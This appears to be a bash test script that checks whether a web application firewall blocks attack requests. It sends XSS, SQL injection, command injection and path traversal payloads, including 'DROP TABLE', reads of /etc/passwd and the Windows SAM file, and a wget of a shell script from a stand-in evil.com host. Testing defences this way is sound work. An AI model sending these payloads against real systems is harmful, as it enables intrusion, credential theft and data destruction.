#!/bin/bash
# WAF Attack Simulation Test Script
# =================================

set -e

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

# Configuration
WAF_URL="${WAF_URL:-http://localhost:8080}"
REPORT_FILE="test-report-$(date +%Y%m%d-%H%M%S).txt"

# Counters
TOTAL=0
BLOCKED=0
ALLOWED=0
ERRORS=0

# Functions
log() {
    echo -e "${BLUE}[TEST]${NC} $1"
}

success() {
    echo -e "${GREEN}[PASS]${NC} $1"
    ((BLOCKED++))
}

fail() {
    echo -e "${RED}[FAIL]${NC} $1"
    ((ALLOWED++))
}

error() {
    echo -e "${YELLOW}[ERROR]${NC} $1"
    ((ERRORS++))
}

test_attack() {
    local name="$1"
    local url="$2"
    local expected="$3"
    
    ((TOTAL++))
    
    response=$(curl -s -o /dev/null -w "%{http_code}" "$url" 2>/dev/null || echo "000")
    
    if [ "$response" = "$expected" ]; then
        success "$name - Status: $response (Expected: $expected)"
        echo "[BLOCKED] $name | Status: $response | URL: $url" >> "$REPORT_FILE"
    elif [ "$response" = "000" ]; then
        error "$name - Connection Error"
        echo "[ERROR] $name | Connection Failed | URL: $url" >> "$REPORT_FILE"
    else
        fail "$name - Status: $response (Expected: $expected)"
        echo "[ALLOWED] $name | Status: $response | URL: $url" >> "$REPORT_FILE"
    fi
}

test_xss() {
    echo -e "\n${YELLOW}=== XSS Attack Tests ===${NC}"
    
    test_attack "Basic script tag" "$WAF_URL/?q=<script>alert('XSS')</script>" "403"
    test_attack "Event handler img" "$WAF_URL/?q=<img src=x onerror=alert(1)>" "403"
    test_attack "SVG onload" "$WAF_URL/?q=<svg onload=alert(1)>" "403"
    test_attack "Body onload" "$WAF_URL/?q=<body onload=alert(1)>" "403"
    test_attack "JavaScript URI" "$WAF_URL/?q=javascript:alert('XSS')" "403"
}

test_sqli() {
    echo -e "\n${YELLOW}=== SQL Injection Tests ===${NC}"
    
    test_attack "Basic OR bypass" "$WAF_URL/?id=1' OR '1'='1" "403"
    test_attack "Comment injection" "$WAF_URL/?username=admin'--" "403"
    test_attack "UNION SELECT" "$WAF_URL/?id=1 UNION SELECT NULL--" "403"
    test_attack "SLEEP injection" "$WAF_URL/?id=1 AND SLEEP(5)--" "403"
    test_attack "DROP TABLE" "$WAF_URL/?id=1; DROP TABLE users--" "403"
}

test_rce() {
    echo -e "\n${YELLOW}=== Command Injection Tests ===${NC}"
    
    test_attack "Semicolon ls" "$WAF_URL/?cmd=;ls" "403"
    test_attack "Pipe whoami" "$WAF_URL/?cmd=|whoami" "403"
    test_attack "Backtick id" "$WAF_URL/?cmd=\`id\`" "403"
    test_attack "Cat passwd" "$WAF_URL/?cmd=;cat /etc/passwd" "403"
    test_attack "Wget shell" "$WAF_URL/?cmd=;wget http://evil.com/shell.sh" "403"
}

test_lfi() {
    echo -e "\n${YELLOW}=== LFI Tests ===${NC}"
    
    test_attack "Basic traversal" "$WAF_URL/?file=../../etc/passwd" "403"
    test_attack "Deep traversal" "$WAF_URL/?file=../../../etc/passwd" "403"
    test_attack "Windows traversal" "$WAF_URL/?file=..\\..\\..\\windows\\system32\\config\\sam" "403"
    test_attack "Proc self environ" "$WAF_URL/?file=/proc/self/environ" "403"
}

test_normal() {
    echo -e "\n${YELLOW}=== Normal Request Tests (Should be ALLOWED) ===${NC}"
    
    test_attack "Normal search" "$WAF_URL/?q=hello" "200"
    test_attack "Normal page" "$WAF_URL/?page=about" "200"
    test_attack "Normal ID" "$WAF_URL/?id=123" "200"
}

print_summary() {
    echo -e "\n${YELLOW}==================================${NC}"
    echo -e "${YELLOW}     TEST SUMMARY${NC}"
    echo -e "${YELLOW}==================================${NC}"
    echo -e "Total Tests:    $TOTAL"
    echo -e "${GREEN}Blocked:       $BLOCKED${NC}"
    echo -e "${RED}Allowed:       $ALLOWED${NC}"
    echo -e "${YELLOW}Errors:        $ERRORS${NC}"
    
    if [ $ALLOWED -eq 0 ] && [ $ERRORS -eq 0 ]; then
        echo -e "\n${GREEN}All attack attempts were blocked successfully!${NC}"
    else
        echo -e "\n${RED}Some attacks were not blocked. Review needed.${NC}"
    fi
    
    echo -e "\nReport saved to: $REPORT_FILE"
}

# Main
main() {
    echo -e "${BLUE}==================================${NC}"
    echo -e "${BLUE}     WAF Attack Simulation${NC}"
    echo -e "${BLUE}==================================${NC}"
    echo -e "Target: $WAF_URL"
    echo -e "Report: $REPORT_FILE"
    
    # Initialize report
    echo "WAF Attack Test Report - $(date)" > "$REPORT_FILE"
    echo "Target: $WAF_URL" >> "$REPORT_FILE"
    echo "========================================" >> "$REPORT_FILE"
    
    # Run tests
    test_xss
    test_sqli
    test_rce
    test_lfi
    test_normal
    
    # Print summary
    print_summary
}

# Parse arguments
case "${1:-all}" in
    --xss)
        test_xss
        ;;
    --sqli)
        test_sqli
        ;;
    --rce)
        test_rce
        ;;
    --lfi)
        test_lfi
        ;;
    --all)
        main
        ;;
    --help)
        echo "Usage: $0 [--xss|--sqli|--rce|--lfi|--all]"
        ;;
    *)
        echo "Unknown option: $1"
        echo "Usage: $0 [--xss|--sqli|--rce|--lfi|--all]"
        exit 1
        ;;
esac
